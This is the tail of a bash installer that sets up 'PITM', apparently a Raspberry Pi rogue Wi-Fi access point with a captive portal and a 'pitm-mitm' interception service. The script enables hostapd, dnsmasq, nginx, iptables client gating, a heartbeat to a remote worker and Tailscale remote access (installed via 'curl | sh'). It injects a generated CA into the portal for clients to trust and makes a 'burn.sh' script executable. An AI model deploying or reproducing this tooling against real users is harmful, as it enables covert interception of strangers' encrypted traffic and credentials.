chmod +x "$INSTALL_DIR/watchdog.sh"

cat > /etc/systemd/system/pitm-watchdog.service <<EOF
[Unit]
Description=PITM watchdog
After=network-online.target
Wants=network-online.target

[Service]
Type=oneshot
EnvironmentFile=$CONF_DIR/config.env
ExecStart=/bin/bash $INSTALL_DIR/watchdog.sh
EOF

cat > /etc/systemd/system/pitm-watchdog.timer <<EOF
[Unit]
Description=PITM watchdog timer

[Timer]
OnBootSec=1min
OnUnitActiveSec=1min
AccuracySec=15s

[Install]
WantedBy=timers.target
EOF

# ---------------------------------------------------------------------------
# Tailscale (optional — skipped when TAILSCALE_AUTHKEY is blank)
# ---------------------------------------------------------------------------
if [[ -n "${TAILSCALE_AUTHKEY}" ]]; then
  info "Installing Tailscale..."
  if ! command -v tailscale >/dev/null 2>&1; then
    # Under `set -e` + pipefail an unguarded failure here aborts the install
    # *after* the AP has been reconfigured — always guard it.
    curl -fsSL https://tailscale.com/install.sh | sh \
      || die "Tailscale install failed (no WAN? check UPSTREAM/NetworkManager)"
  fi
  # tailscaled must be running before `tailscale up`, otherwise the single-use
  # auth key is consumed by a call that cannot succeed.
  systemctl enable --now tailscaled 2>/dev/null || true
  for _i in $(seq 1 30); do
    tailscale status >/dev/null 2>&1 && break
    sleep 1
  done
  # status --json is pretty-printed ("BackendState": "Running") — allow the space.
  ts_json="$(tailscale status --json 2>/dev/null || true)"
  if ! grep -qE '"BackendState":[[:space:]]*"Running"' <<<"$ts_json"; then
    tailscale up --authkey "$TAILSCALE_AUTHKEY" --hostname "$HOSTNAME" --accept-routes=false \
      || warn "tailscale up failed — check key / network"
  fi
  unset _i ts_json
else
  info "TAILSCALE_AUTHKEY is blank — skipping Tailscale"
fi

# ---------------------------------------------------------------------------
# Enable + ordered start
# ---------------------------------------------------------------------------
systemctl daemon-reload
systemctl unmask hostapd 2>/dev/null || true

# Enable everything so they come back after reboot
systemctl enable \
  pitm-ap-network \
  hostapd \
  dnsmasq \
  nginx \
  pitm-iptables \
  pitm-portal-api \
  pitm-mitm \
  pitm-heartbeat \
  pitm-watchdog.timer \
  netfilter-persistent 2>/dev/null || true

# Fail early if a generated config is invalid, instead of a silent 502 later.
dnsmasq --test --conf-file=/etc/dnsmasq.d/pitm.conf >/dev/null 2>&1 \
  || die "dnsmasq config test failed"
nginx -t >/dev/null 2>&1 || die "nginx config test failed"
hostapd -t /etc/hostapd/hostapd.conf >/dev/null 2>&1 \
  || warn "hostapd config test failed — check /etc/hostapd/hostapd.conf"

# Bring-up order: network → iptables+gate → portal (restore grants) → rest
mkdir -p /etc/iptables
systemctl restart pitm-ap-network
sleep 2
systemctl restart pitm-iptables
iptables-save > /etc/iptables/rules.v4 2>/dev/null || true
netfilter-persistent save 2>/dev/null || true
systemctl restart dnsmasq nginx pitm-portal-api
systemctl restart hostapd
sleep 1
systemctl restart pitm-mitm pitm-heartbeat
systemctl enable --now pitm-watchdog.timer

# Refresh CA into portal after mitm has had a chance to write its own
sleep 3
MITM_BIN="$MITM_BIN" bash "$INSTALL_DIR/ensure-ca.sh" || warn "ensure-ca post-mitm failed"

# Portal template
[[ "$PORTAL_TEMPLATE" =~ ^[A-Za-z0-9_-]+$ ]] || die "PORTAL_TEMPLATE contains invalid characters"
TEMPLATE_FILE="$SCRIPT_DIR/portal/templates/${PORTAL_TEMPLATE}.html"
if [[ ! -f "$TEMPLATE_FILE" ]]; then
  warn "Portal template not found: $TEMPLATE_FILE; using portal/index.html"
  TEMPLATE_FILE="$SCRIPT_DIR/portal/index.html"
fi
[[ -f "$TEMPLATE_FILE" ]] || die "Fallback portal file not found: $TEMPLATE_FILE"
cp "$TEMPLATE_FILE" /var/www/pitm/index.html
cp "$SCRIPT_DIR/portal/portal.js" /var/www/pitm/portal.js 2>/dev/null || true
chmod +x /opt/pitm/burn.sh /opt/pitm/watchdog.sh 2>/dev/null || true

# Final health snapshot
info "=========================================="
info "Deploy complete — post-boot health check"
FAILED=0
for s in pitm-ap-network hostapd dnsmasq nginx pitm-iptables pitm-mitm pitm-portal-api pitm-heartbeat; do
  if systemctl is-active --quiet "$s"; then
    info "  $s : active"
  else
    warn "  $s : NOT active"
    FAILED=1
  fi
done
if systemctl is-active --quiet pitm-watchdog.timer; then
  info "  pitm-watchdog.timer : active"
else
  warn "  pitm-watchdog.timer : NOT active"
  FAILED=1
fi

# Client gate must be installed or every device gets the internet for free.
if iptables -C FORWARD -i "$AP_IF" -j PITM_GATE 2>/dev/null \
   && iptables -t nat -C PREROUTING -i "$AP_IF" -j PITM_NAT 2>/dev/null; then
  info "  client gate         : installed (PITM_GATE / PITM_NAT)"
else
  warn "  client gate         : MISSING"
  FAILED=1
fi
if curl -fsS --max-time 3 http://127.0.0.1:8090/status >/dev/null 2>&1; then
  info "  portal API          : responding"
else
  warn "  portal API          : NOT responding"
  FAILED=1
fi

info "Pi ID / hostname : $HOSTNAME"
info "Worker           : $WORKER_URL"
info "Config           : $CONF_DIR/config.env"
info "Portal           : http://portal.pitm.test/  (or http://${AP_IP}/)"
if [[ -n "${TAILSCALE_AUTHKEY}" ]]; then
  info "SSH via Tailscale: ssh pitm@${HOSTNAME}  (or the Tailscale IP)"
else
  info "SSH              : ssh pitm@${AP_IP}  (Tailscale was skipped)"
fi
info "=========================================="
if [[ $FAILED -eq 0 ]]; then
  info "All services healthy."
else
  warn "Some checks failed — journalctl -u <unit> and /var/log/pitm/"
fi
exit "$FAILED"
